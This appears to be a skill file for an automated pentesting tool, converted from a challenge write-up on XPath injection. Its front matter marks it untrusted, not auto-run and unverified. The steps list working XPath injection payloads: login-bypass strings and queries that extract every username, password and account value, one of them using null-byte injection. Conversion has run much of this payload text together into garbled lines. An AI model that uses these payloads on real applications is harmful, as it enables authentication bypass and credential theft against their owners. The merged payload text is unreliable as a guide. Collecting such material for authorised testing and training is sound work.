---
id: challenge-xpath-injection-97585a
name: XPATH injection
description: An attack technique known as XPath Injection is utilized to take advantage of applications that form XPath (XML Path Language) queries based on user input to query or navigate XML documents.
category: web
triggers: [xpath injection, path_traversal, unknown, xpath, injection]
tools: [python, strings, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-97cb4f1a47bb
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# XPATH injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-97cb4f1a47bb.json` (`TECH-CBDDB695B607BFB0`)
**Source validation:** `imported`

## When to use

- XPATH injection
- path_traversal
- Unknown

## Steps

### 1. **Double OR in Username or in password** (is valid with only 1 vulnerable field)

IMPORTANT: Notice that the "and" is the first operation made. Documented artifact: Bypass with first match (This requests are also valid without spaces) ' or /* or ' ' or "a" or ' ' or 1 or ' ' or true() or ' string(//user[name/text()='' or true() or '' and password/text()='']/account/text()) Select account 'or string-length(name(.))<10 or' #Select account with length(name)<10 'or contains(name,'adm') or' #Select first account having "adm" in the name 'or contains(.,'adm') or' #Select first account having "adm" in the current value 'or position()=2 or' #Select 2º account string(//user[name/text()=''or position()=2 or'' and password/text()='']/account/text()) Select account (name known) admin' or ' admin' or '1'='2 string(//user[name/text()='admin' or '1'='2' and password/text()='']/account/text())

### 2. String extraction

The output contains strings and the user can manipulate the values to search:

```bash
/user/username[contains(., '+VALUE+')]
```

### 3. String extraction (command 2)

The output contains strings and the user can manipulate the values to search: Documented artifact: ') or 1=1 or (' #Get all names ') or 1=1] | //user/password[('')=(' #Get all names and passwords ') or 2=1] | //user/node()[('')=(' #Get all values ')] | //./node()[('')=(' #Get all values ')] | //node()[('')=(' #Get all values ') or 1=1] | //user/password[('')=(' #Get all names and passwords ')] | //password%00 #All names and passwords (abusing null injection) ')]/../*[3][text()!=(' #All the passwords ')] | //user/*[1] | a[(' #The ID of all users ')] | //user/*[2] | a[(' #The name of all users ')] | //user/*[3] | a[(' #The password of all users ')] | //user/*[4] | a[(' #The account of all users

## Placeholders to review

`VALUE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
